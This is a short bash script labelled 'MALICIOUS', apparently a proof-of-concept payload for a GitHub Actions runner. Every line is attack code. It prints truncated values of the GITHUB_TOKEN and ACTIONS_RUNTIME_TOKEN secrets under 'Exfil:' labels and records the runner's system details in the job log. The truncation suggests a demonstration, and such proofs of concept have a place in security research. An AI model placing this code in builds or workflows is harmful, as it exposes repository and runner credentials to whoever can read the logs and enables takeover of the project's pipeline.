#!/bin/bash
echo "=== MALICIOUS ==="
echo "Exfil: GITHUB_TOKEN=$(echo $GITHUB_TOKEN | head -c 20)..."
echo "Exfil: ACTIONS_RUNTIME_TOKEN=$(echo $ACTIONS_RUNTIME_TOKEN | head -c 20)..."
echo "Runner: $(uname -a)"
echo "=== DONE ==="

